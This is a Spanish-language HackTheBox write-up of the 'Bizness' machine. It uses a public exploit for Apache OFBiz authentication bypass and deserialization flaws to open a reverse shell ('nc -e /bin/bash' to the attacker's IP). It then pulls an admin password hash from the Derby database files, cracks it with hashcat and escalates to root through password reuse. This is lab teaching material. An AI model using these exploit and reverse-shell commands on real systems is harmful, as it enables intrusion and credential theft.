---
title: Bizness
os: Linux
published: 2026-12-30
tags:
  [Apache OFBiz Exploitation, Analysis of OFBiz, Cracking Hashes, eWPT, Easy]
category: HackTheBox
---

## Información Básica

**Bizness** es una máquina **Linux** de dificultad fácil centrada en **Apache OFBiz**. La idea es aprovechar un _authentication bypass_ en el **OFBiz** expuesto para conseguir RCE; analizar después su código para entender cómo almacena los hashes, y terminar adaptando el hash encontrado a un formato crackeable para obtener la contraseña de `root`.

### Técnicas vistas

- Apache OFBiz Exploitation (Authentication Bypass)
- Analysis of OFBiz code to understand the hashed storage mechanism
- Adapting found hashes to a crackable format
- Cracking Hashes [Privilege Escalation]

### Preparación

- eWPT

---

## Reconocimiento

### Nmap

Iniciaremos el escaneo de **Nmap** con la siguiente línea de comandos:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.129.6.60 -oG nmap/allPorts
```

:::tip
Repaso rápido de los flags: `-p-` escanea los 65535 puertos, `--open` filtra solo los abiertos, `-sS` hace un _SYN scan_ (más rápido y sigiloso), `--min-rate 5000` fuerza un mínimo de paquetes por segundo, `-n` evita la resolución DNS y `-Pn` asume que el host está vivo (sin _ping_ previo).
:::

```
PORT      STATE SERVICE REASON
22/tcp    open  ssh     syn-ack ttl 63
80/tcp    open  http    syn-ack ttl 63
443/tcp   open  https   syn-ack ttl 63
37201/tcp open  unknown syn-ack ttl 63
```

Ahora con la función **extractPorts** (_Función de S4vitar_), extraeremos los puertos abiertos y nos los copiaremos al clipboard para hacer un escaneo más profundo:

```bash
nmap -sVC -p22,80,443,37201 10.129.6.60 -oN nmap/targeted
```

```
PORT      STATE SERVICE    VERSION
22/tcp    open  ssh        OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
| ssh-hostkey:
|   3072 3e:21:d5:dc:2e:61:eb:8f:a6:3b:24:2a:b7:1c:05:d3 (RSA)
|   256 39:11:42:3f:0c:25:00:08:d7:2f:1b:51:e0:43:9d:85 (ECDSA)
|_  256 b0:6f:a0:0a:9e:df:b1:7a:49:78:86:b2:35:40:ec:95 (ED25519)
80/tcp    open  http       nginx 1.18.0
|_http-title: Did not follow redirect to https://bizness.htb/
|_http-server-header: nginx/1.18.0
443/tcp   open  ssl/http   nginx 1.18.0
|_http-server-header: nginx/1.18.0
| ssl-cert: Subject: organizationName=Internet Widgits Pty Ltd/stateOrProvinceName=Some-State/countryName=UK
| Not valid before: 2023-12-14T20:03:40
|_Not valid after:  2328-11-10T20:03:40
| tls-nextprotoneg:
|_  http/1.1
|_ssl-date: TLS randomness does not represent time
| tls-alpn:
|_  http/1.1
|_http-title: Did not follow redirect to https://bizness.htb/
37201/tcp open  tcpwrapped
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

De este escaneo sacamos varias cosas:

- Los puertos `80` y `443` redirigen a `https://bizness.htb/`, así que ya tenemos el dominio de la máquina.
- El `22` es un **OpenSSH 8.4p1** de **Debian 11**. Sin credenciales, de momento no nos sirve.
- El `37201` aparece como `tcpwrapped`: acepta la conexión, pero la cierra sin enviar nada, por lo que **Nmap** no puede identificar el servicio. Lo dejamos apuntado y nos centramos en la web.

## bizness.htb

Como el servidor nos redirige a un dominio que nuestro equipo no sabe resolver, lo añadimos al `/etc/hosts`:

```bash
echo "10.129.6.60 bizness.htb" | sudo tee -a /etc/hosts
```

Si ahora entramos en `https://bizness.htb`, veremos la web corporativa de **BizNess Incorporated**:

![Web de BizNess Incorporated](./1.png)

### whatweb

Antes de seguir, identificamos las tecnologías que hay detrás con **whatweb**:

```bash
❯ whatweb http://bizness.htb
http://bizness.htb [301 Moved Permanently] Country[RESERVED][ZZ], HTTPServer[nginx/1.18.0], IP[10.129.6.60], RedirectLocation[https://bizness.htb/], Title[301 Moved Permanently], nginx[1.18.0]
https://bizness.htb/ [200 OK] Bootstrap, Cookies[JSESSIONID], Country[RESERVED][ZZ], Email[info@bizness.htb], HTML5, HTTPServer[nginx/1.18.0], HttpOnly[JSESSIONID], IP[10.129.6.60], JQuery, Lightbox, Script, Title[BizNess Incorporated], nginx[1.18.0]
```

:::note
La cookie `JSESSIONID` es la que usan por defecto las aplicaciones **Java** para gestionar la sesión. Es decir, **nginx** solo hace de _proxy_ inverso y por detrás hay un servidor de aplicaciones Java, algo que la portada no deja ver.
:::

### Fuzzing de directorios

Vamos a buscar rutas que no estén enlazadas desde la portada, usando **ffuf** con un diccionario de **SecLists**:

```bash
❯ ffuf -u https://bizness.htb/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -k -mc 200

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.3.0
________________________________________________

 :: Method           : GET
 :: URL              : https://bizness.htb/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200
________________________________________________

control                 [Status: 200, Size: 34633, Words: 10468, Lines: 492, Duration: 180ms]
:: Progress: [29999/29999] :: Job [1/1] :: 632 req/sec :: Duration: [0:00:44] :: Errors: 1 ::
```

Encontramos una única ruta, `/control`, así que repetimos el fuzzing dentro de ella:

```bash
❯ ffuf -u https://bizness.htb/control/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -k -mc 200 -fl 492

        /'___\  /'___\           /'___\
       /\ \__/ /\ \__/  __  __  /\ \__/
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/
         \ \_\   \ \_\  \ \____/  \ \_\
          \/_/    \/_/   \/___/    \/_/

       v2.3.0
________________________________________________

 :: Method           : GET
 :: URL              : https://bizness.htb/control/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200
 :: Filter           : Response lines: 492
________________________________________________

logout                  [Status: 200, Size: 10757, Words: 1182, Lines: 180, Duration: 1859ms]
view                    [Status: 200, Size: 9309, Words: 913, Lines: 141, Duration: 535ms]
main                    [Status: 200, Size: 9309, Words: 913, Lines: 141, Duration: 433ms]
help                    [Status: 200, Size: 10757, Words: 1182, Lines: 180, Duration: 1504ms]
login                   [Status: 200, Size: 11061, Words: 1236, Lines: 186, Duration: 2519ms]
views                   [Status: 200, Size: 9309, Words: 913, Lines: 141, Duration: 307ms]
qrcode                  [Status: 200, Size: 10757, Words: 1182, Lines: 180, Duration: 1075ms]
forgotPassword          [Status: 200, Size: 11061, Words: 1442, Lines: 175, Duration: 2487ms]
```

:::tip
Repaso de los flags: `-k` ignora los errores del certificado (es autofirmado), `-mc 200` muestra solo las respuestas con código `200` y `-fl 492` descarta las que tienen 492 líneas. Ese número sale del primer fuzzing: es el tamaño de la página genérica de `/control`, y sin el filtro nos llenaría la salida de falsos positivos.
:::

Ahora sí aparecen rutas interesantes, como `login`, `forgotPassword` o `main`.

### Panel de Apache OFBiz

Al entrar en `https://bizness.htb/control/login` nos encontramos con el panel de login de **Apache OFBiz**, un ERP de código abierto escrito en **Java**, lo que encaja con la cookie `JSESSIONID` de antes:

![Panel de login de Apache OFBiz](./2.png)

En el pie de página, abajo a la derecha, se filtra la versión: **18.12**.

:::important
La rama **18.12** tiene dos vulnerabilidades críticas que se explotan **sin autenticación**: **CVE-2023-49070** (corregida en la 18.12.10) y **CVE-2023-51467** (corregida en la 18.12.11). El panel solo muestra la rama, no la revisión exacta, así que habrá que comprobar si esta instancia es vulnerable.
:::

# Explotación

## Authentication Bypass en Apache OFBiz (CVE-2023-51467)

El fallo **CVE-2023-51467** permite saltarse la autenticación de **OFBiz**: enviando un parámetro de login vacío (`requirePasswordChange=Y` con usuario y contraseña en blanco) la comprobación se evalúa como verdadera y se accede a funcionalidad reservada. Encadenado con **CVE-2023-49070**, se abusa del endpoint de la vieja interfaz **XML-RPC**, que deserializa objetos **Java** sin control, para conseguir ejecución remota de comandos.

Hay varios exploits públicos que automatizan todo el proceso. Usaremos el de `jakabakos`, que genera el _payload_ serializado y lo envía por nosotros:

```bash
❯ git clone https://github.com/jakabakos/Apache-OFBiz-Authentication-Bypass
Clonando en 'Apache-OFBiz-Authentication-Bypass'...
remote: Enumerating objects: 19, done.
remote: Total 19 (delta 3), reused 7 (delta 1), pack-reused 5 (from 1)
Recibiendo objetos: 100% (19/19), 51.44 MiB | 12.59 MiB/s, listo.
Resolviendo deltas: 100% (3/3), listo.
```

Antes de lanzarlo, nos ponemos a la escucha con **nc** en el puerto que vamos a usar para la _reverse shell_:

```bash
nc -nvlp 444
```

Y ejecutamos el exploit indicándole la URL y el comando a ejecutar en la máquina víctima:

```bash
❯ python3 exploit.py --url https://bizness.htb --cmd "nc -e /bin/bash 10.10.15.153 444"
[+] Generating payload...
[+] Payload generated successfully.
[+] Sending malicious serialized payload...
[+] The request has been successfully sent. Check the result of the command.
```

:::note
`nc -e /bin/bash 10.10.15.153 444` ejecuta en la víctima un **nc** que, al conectar con nuestra IP (`10.10.15.153`, la del VPN) por el puerto `444`, le entrega una `/bin/bash`. Es la _reverse shell_ clásica; ajusta la IP a la que tengas en `tun0`.
:::

En la escucha recibimos la conexión como el usuario `ofbiz`, y de paso leemos la primera flag:

```bash
ofbiz@bizness:/opt/ofbiz$ whoami
ofbiz
ofbiz@bizness:/opt/ofbiz$ cd ~
ofbiz@bizness:~$ ls
user.txt
ofbiz@bizness:~$ cat user.txt
af461b554aa77a7f...
```

:::tip
La shell que llega es muy limitada (sin historial ni autocompletado). Conviene hacer un **tratamiento de la TTY** (`script /dev/null -c bash`, `Ctrl+Z`, `stty raw -echo; fg`, `export TERM=xterm`) para trabajar con comodidad.
:::

# Escalada de privilegios

## Enumerando la base de datos de OFBiz

Con la shell como `ofbiz`, toca enumerar el sistema en busca de material que nos sirva para escalar. Como estamos dentro de una aplicación **Apache OFBiz**, lo lógico es mirar dónde guarda sus datos.

OFBiz usa **Apache Derby** como base de datos embebida, y sus ficheros viven aquí:

```bash
ofbiz@bizness:~$ ls /opt/ofbiz/runtime/data/derby/ofbiz/seg0
```

El directorio `seg0` contiene los ficheros de datos de Derby. Son **binarios**, así que un `cat` no se ve bien; en su lugar usamos **strings** para extraer las cadenas legibles y filtramos por los campos que nos interesan:

```bash
find /opt/ofbiz/runtime/data/derby/ofbiz/seg0 -type f -exec strings -a -f {} + | grep -iE 'currentPassword|SHA\$'
```

Entre los resultados aparece el registro del usuario `admin`, cuyo campo `currentPassword` guarda la contraseña en un formato propio de OFBiz:

```
ofbiz@bizness:/opt/ofbiz$ find /opt/ofbiz/runtime/data/derby/ofbiz/seg0 -type f -exec strings -a -f {} + | grep -iE 'currentPassword|SHA$'
/opt/ofbiz/runtime/data/derby/ofbiz/seg0/c54d0.dat:                 <eeval-UserLogin createdStamp="2023-12-16 03:40:23.643" createdTxStamp="2023-12-16 03:40:23.445" currentPassword="$SHA$d$uP0_QaVBpDWFeo8-dRzDqRwXQ2I" enabled="Y" hasLoggedOut="N" lastUpdatedStamp="2023-12-16 03:44:54.272" lastUpdatedTxStamp="2023-12-16 03:44:54.213" requirePasswordChange="N" userLoginId="admin"/>
/opt/ofbiz/runtime/data/derby/ofbiz/seg0/c6650.dat: "$SHA$d$uP0_QaVBpDWFeo8-dRzDqRwXQ2I
```

:::note
Este valor no es la contraseña, sino un **hash**. El prefijo `$SHA$` indica el mecanismo con el que OFBiz deriva y almacena la contraseña; habrá que adaptarlo a un formato que entiendan **hashcat** o **john** antes de intentar crackearlo.
:::

## Crackeando el hash

El formato `$SHA$d$uP0_QaVBpDWFeo8-dRzDqRwXQ2I` de OFBiz se compone de tres partes separadas por `$`: el algoritmo (`SHA`, en realidad **SHA-1**), el **salt** (`d`) y el **hash** en sí, codificado en **base64 _url-safe_**. **hashcat** no entiende ese envoltorio, así que primero decodificamos el hash a hexadecimal:

```bash
❯ python3 -c 'import base64; print(base64.urlsafe_b64decode("uP0_QaVBpDWFeo8-dRzDqRwXQ2I=").hex())'
b8fd3f41a541a435857a8f3e751cc3a91c174362
```

OFBiz calcula el hash como `sha1(salt + password)`, que es justo el modo **120** de hashcat (`sha1($salt.$pass)`). Preparamos el fichero con el formato `hash:salt`:

```bash
echo 'b8fd3f41a541a435857a8f3e751cc3a91c174362:d' > hash.txt
```

Y lanzamos el ataque de diccionario con **rockyou**:

```bash
❯ hashcat -m 120 -a 0 hash.txt /usr/share/wordlists/rockyou.txt
```

```
b8fd3f41a541a435857a8f3e751cc3a91c174362:d:monkeybizness

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 120 (sha1($salt.$pass))
Hash.Target......: b8fd3f41a541a435857a8f3e751cc3a91c174362:d
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
```

En apenas un segundo lo rompe. Lo recuperamos con `--show`:

```bash
❯ hashcat -m 120 hash.txt --show
b8fd3f41a541a435857a8f3e751cc3a91c174362:d:monkeybizness
```

La contraseña del `admin` de OFBiz es **`monkeybizness`**. El siguiente paso es reutilizada para el usuario local. Y, en efecto, `root` usa la misma contraseña, así que un simple `su` nos entrega la máquina:

```bash
ofbiz@bizness:/opt/ofbiz$ su root
Password: monkeybizness
root@bizness:/opt/ofbiz# whoami
root
root@bizness:/opt/ofbiz# cat /root/root.txt
c7cf029b49ead8...
```

Con la contraseña del `admin` de OFBiz reutilizada para `root`, ya somos **root** y podemos leer la flag final. Máquina completada.

[Pwned!](https://labs.hackthebox.com/achievement/machine/1992274/582)

---
